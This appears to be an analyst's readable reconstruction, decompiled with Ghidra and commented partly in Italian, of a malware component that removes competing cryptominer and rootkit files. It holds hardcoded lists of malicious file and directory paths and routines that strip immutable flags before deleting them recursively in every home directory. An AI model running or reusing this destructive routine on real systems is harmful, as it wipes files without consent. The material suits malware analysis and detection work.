/*
 * knrm: cancellazione di file e directory, whitelist
 *
 * Ricostruzione leggibile dal dump Ghidra: NON è il sorgente originale e non è
 * not meant to be compiled. Names and comments are the analyst's.
 * The tables are read from the binary. Raw dump:
 * ../decompiled/a8c6ea842d9bd64d_knrm_x64.c
 */

static const char *STATIC_WHITELIST[] = {        /* confronto per sottostringa */
    "bin/busybox", "shadowsocks", "kool", "wine", "dhpcd", "apcid",
    "/usr/bin/LicGen_Linux", "gamedbd", "uniquenamed", "ffmpeg", "QDMS", "docker", "ngrok",
    "aliyun", "qDmcd", "qRPlayerCenter", "v2ray", "gitlab-runner", "hdsfusemnt",
    "qtvagent", "scemd", "alice", "AccountingServerEmulator-Linux", "/app-data/miners/",
    "/ngfw/usr/local/sf/bin/",
};

static const char *KNOWN_DIRS[] = {              /* rimosse ricorsivamente */
    "/tmp/.x", "/tmp/.xm", "/tmp/.iokb21", "/var/tmp/...", "/tmp/.tmp", "/usr/cpu/bin",
    "'/var/tmp/ '", "/tmp/.X12-unix", "/var/tmp/.\"     \"", "/dev/shm/.     ",
    "/dev/shm/. .", "/dev/shm/.bin", "/tmp/.mountfs", "/tmp/seconfig", "/tmp/.X19-unix",
    "/tmp/.X25-unix", "/tmp/.X2I-unix", "/.cache", "/var/....", "/var/tmp/.lopata",
    "/var/tmp/x", "/usr/.work", "/tmp/xrexem", "/tmp/.ice-unix", "/PCDN", "/var/tmp/.xrx",
    "/var/tmp/.x", "/var/tmp/.wintsk", "/dev/shm/.a", "/dev/shm/.      ", "/dev/shm/.Xck1",
    "/tmp/.X2cc-unix", "/etc/.sftp", "/var/tmp/.cache/.system", "/var/lib/cudo-miner",
    "/.fly", "/var/tmp/.update-logs", "/usr/bin/.system", "/usr/bin/...",
    "/lib/pqdrpuetpe", "/opt/bitdefender-security-tools", "/usr/local/qcloud/monitor",
    "/usr/local/qcloud/tat_agent", "/usr/local/qcloud/YunJing", "/tmp/.X281-unix",
    "/tmp/.perf.c",
};

static const char *KNOWN_FILES[] = {
    "/etc/newinit.sh", "/etc/seconfig/xorgg", "/tmp/seconfig/xorgg", "/bin/.syslog",
    "/bin/httpsd", "/dev/shm/bash", "/dev/shm/pty8", "/etc/ceurnad",
    "/etc/cron.hourly/cron.sh", "/etc/cron.hourly/gcc.sh", "/etc/cron.hourly/gcc4.sh",
    "/etc/libstdc", "/etc/jourxlv", "/etc/sysxlj", "/lib/libudev.so", "/lib/udev/debug",
    "/lib/udev/udev", "/tmp/init", "/tmp/initb", "/tmp/.iokb21", "/tmp/bash", "/tmp/pty8",
    "/tmp/samba", "/tmp/squid64", "/tmp/su", "/tmp/sysem", "/tmp/xm32", "/tmp/xm64",
    "/usr/bin/.main", "/var/.syslog", "/var/lock/bash", "/var/lock/pty8", "/var/run/bash",
    "/var/run/pty8", "/var/tmp/bash", "/var/tmp/pty8", "/var/tmp/.../sshd",
    "/etc/cron.hourly/placekeeper", "/tmp/.X12-unix/upd", "/tmp/.main", "/tmp/.koworker",
    "/dev/shm/pty", "/dev/shm/pty4", "/var/tmp/pty4", "/var/lock/pty4", "/var/run/pty4",
    "/run/lock/pty", "/run/pty", "/var/lock/pty", "/var/run/pty", "/var/tmp/pty",
    "/dev/shm/pty3", "/var/tmp/pty3", "/var/lock/pty3", "/var/run/pty3", "/tmp/95bS",
    "/tmp/HeTaI", "/usr/bin/bioset", "/usr/bin/kthreadd", "/var/tmp/ip", "/var/tmp/.fast",
    "/var/tmp/.startup", "/var/tmp/libexec", "/etc/zzh", "/tmp/newinit.sh",
    "/var/tmp/Documents/.diicot", "/lib/libprocesshider.so", "/lib64/libprocesshider.so",
    "/usr/lib/libprocesshider.so", "/usr/lib64/libprocesshider.so",
    "/usr/local/lib/libprocesshider.so", "/usr/local/lib64/libprocesshider.so",
    "/var/lib/libprocesshider.so", "/usr/bin/llda", "/bin/llda", "/usr/local/bin/llda",
    "/usr/lib/systemd/systemd-kworkerd", "/bin/perfcc", "/var/tmp/.16", "/var/tmp/snap",
    "/root/.X0-lock", "/usr/local/sbin/ssh-session-gate", "/etc/kswpad",
};

static const char *HOME_DIRS[] = {
    ".configrc", ".system", ".ttp", ".tmp00", ".bashtemp", "minerv3",
    ".configrc4", ".configrc7", ".local/.X11",
};

static const char *HOME_FILES[] = {
    ".cache/.kswapd", "xmra64", "pty", "sysem", "systma", "pty3", "pty4", "pty10",
    "Formula.x86", ".config/cron/perfcc", ".X0-lock",
};

/* FUN_00400521: equivalente di `chattr -i -a` */
static void clear_immutable(const char *path)
{
    /* avvisa e salta se non è un file regolare o una directory */
    int fd = open(path, O_NONBLOCK);
    if (fd == -1)
        return;
    int flags = 0;
    if (ioctl(fd, EXT2_IOC_GETFLAGS, &flags) != -1 && (flags & (EXT2_IMMUTABLE_FL | EXT2_APPEND_FL))) {
        flags &= ~(EXT2_IMMUTABLE_FL | EXT2_APPEND_FL);
        ioctl(fd, EXT2_IOC_SETFLAGS, &flags);
    }
    close(fd);
}

/* FUN_0040069b: STATIC if it has neither PT_DYNAMIC nor PT_INTERP (reads the first 1024 bytes) */
static enum linkage elf_linkage(const char *path)
{
    if (!read_elf_header(path))
        return UNKNOWN;                          /* illeggibile o non ELF */
    for_each_program_header(ph)
        if (ph->p_type == PT_DYNAMIC || ph->p_type == PT_INTERP)
            return DYNAMIC;
    return STATIC;
}

/* FUN_00400980 */
static bool static_is_whitelisted(const char *exe)
{
    return contains_substring_of(exe, STATIC_WHITELIST);
}

/* FUN_004009f3: processi risparmiati dal controllo CPU */
static bool cpu_is_whitelisted(const char *comm, const char *exe)
{
    static const char *NAMES[] = { "firefox", "dhpcd", "Web Content", "kodi.bin", "aswm", "astask" };

    if (!strcmp(exe, "/usr/sbin/sshd") || !strcmp(exe, "/sbin/sshd") ||
        !strcmp(exe, "/usr/lib/systemd/systemd"))
        return true;
    return contains_substring_of(comm, NAMES);
}

/* FUN_00400b0a + FUN_00400aba: rm -r, removing the immutable flag first */
static void remove_tree(const char *path)
{
    for_each_entry_depth_first(path, entry) {    /* nftw, senza seguire i link */
        clear_immutable(entry);
        remove(entry);
    }
}

static void remove_file(const char *path)
{
    clear_immutable(path);
    unlink(path);
}

/* FUN_00400b77 */
static void remove_known_dirs(void)   { for_each(dir, KNOWN_DIRS)   remove_tree(dir); }

/* FUN_00400db7 */
static void remove_known_files(void)  { for_each(file, KNOWN_FILES) remove_file(file); }

/* "every home" = $HOME, the current user's home and the homes of all users in passwd */

/* FUN_00400bc9 */
static void remove_known_home_dirs(void)
{
    for_each(home, all_home_directories())
        for_each(name, HOME_DIRS)
            remove_tree(join(home, name));
}

/* FUN_00400e1e */
static void remove_known_home_files(void)
{
    for_each(home, all_home_directories())
        for_each(name, HOME_FILES)
            remove_file(join(home, name));
}
